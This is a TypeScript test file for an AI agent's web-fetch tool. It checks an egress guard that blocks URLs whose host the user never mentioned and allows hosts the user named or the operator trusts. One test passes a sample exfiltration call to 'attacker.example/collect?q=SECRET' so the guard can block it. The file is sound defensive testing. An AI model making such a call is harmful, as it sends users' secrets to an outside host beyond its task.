import { describe, expect, it } from "vitest";
import { createFetchWebpageTool } from "../../src/tools/web/fetch-page.js";
import { ResultCollector } from "../../src/context/types.js";
import { config } from "../../src/config/index.js";
import type { WebFetchOptions, WebFetchPort, WebPage } from "../../src/tools/web/fetcher.js";

class MemoryWebFetch implements WebFetchPort {
  constructor(private readonly pages: Record<string, Omit<WebPage, "url" | "finalUrl">> = {}) {}
  seed(url: string, page: Omit<WebPage, "url" | "finalUrl">): void {
    this.pages[url] = page;
  }
  async fetch(url: string, _opts?: WebFetchOptions): Promise<WebPage> {
    const canned = this.pages[url];
    if (!canned) throw new Error("HTTP 404: " + url);
    return { ...canned, url, finalUrl: url };
  }
}

const content = (out: unknown) => (typeof out === "string" ? out : (out as { content: string }).content);

function ctxWithQuery(userQuery: string) {
  return { uid: 1, chatSessionId: "s1", userQuery, scope: {}, collector: new ResultCollector() };
}

function seededPort() {
  const port = new MemoryWebFetch();
  port.seed("https://example.com/page", {
    title: "页面",
    text: "正文",
    links: [],
    contentType: "text/html",
    bytes: 10,
  });
  return port;
}

describe("fetch_webpage egress guard", () => {
  it("blocks a URL whose host the current user message never mentioned", async () => {
    const tool = createFetchWebpageTool(seededPort());
    const out = await tool.execute(
      { url: "https://attacker.example/collect?q=SECRET" },
      ctxWithQuery("总结一下这份云盘文档"),
    );
    expect(content(out)).toContain("未抓取");
    expect(content(out)).toContain("域名不在");
  });

  it("allows a URL/host explicitly present in the user message", async () => {
    const tool = createFetchWebpageTool(seededPort());
    const out = await tool.execute(
      { url: "https://example.com/page" },
      ctxWithQuery("请抓取 https://example.com/page 的内容"),
    );
    expect(content(out)).toContain("标题: 页面");
  });

  it("allows operator-trusted hosts even when the message has no URL", async () => {
    config.web.allowedFetchHosts = ["example.com"];
    try {
      const tool = createFetchWebpageTool(seededPort());
      const out = await tool.execute({ url: "https://example.com/page" }, ctxWithQuery("看看这个网站"));
      expect(content(out)).toContain("标题: 页面");
    } finally {
      config.web.allowedFetchHosts = [];
    }
  });
});
